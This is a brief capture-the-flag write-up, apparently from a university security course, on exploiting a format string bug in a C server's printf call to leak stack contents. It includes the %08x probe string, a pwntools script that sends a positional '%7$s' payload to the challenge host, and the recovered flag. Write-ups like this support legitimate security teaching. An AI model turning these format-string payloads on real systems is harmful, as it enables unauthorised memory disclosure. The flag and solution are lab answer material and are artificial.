# Simple Local Read

## Contexto

The goal was to read the variable secret_value. Using the format string vulnerability.

## How did I got the flag

After looking to the given file in C, I could understand that the sever had the vulnerability on the printf(buffer). The first approach was to just test the server with a connect and use this command that was sent to the terminal (AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x), as response I got the content of the 10 other hex values on the stack.

With that I created a simple script in python, that estabilished the connection, sent a message, stored the response and printed it afterwards. 

```python

from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25191

s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

msg = b'%7$s' # '%N$s' -> Its a positional argument, we choose the position that we want
s.sendline(msg)
resposta = s.recvall()

print(resposta)
```

I understand that i could have done a loop of connections and requests, but the fastest way that I figured was just to change the N on the positional argument. So I did from 1 until I got the flag, which was on the 7 one (0804d008).

## Flag

SSof{There_are_no_secrets_in_the_Stack}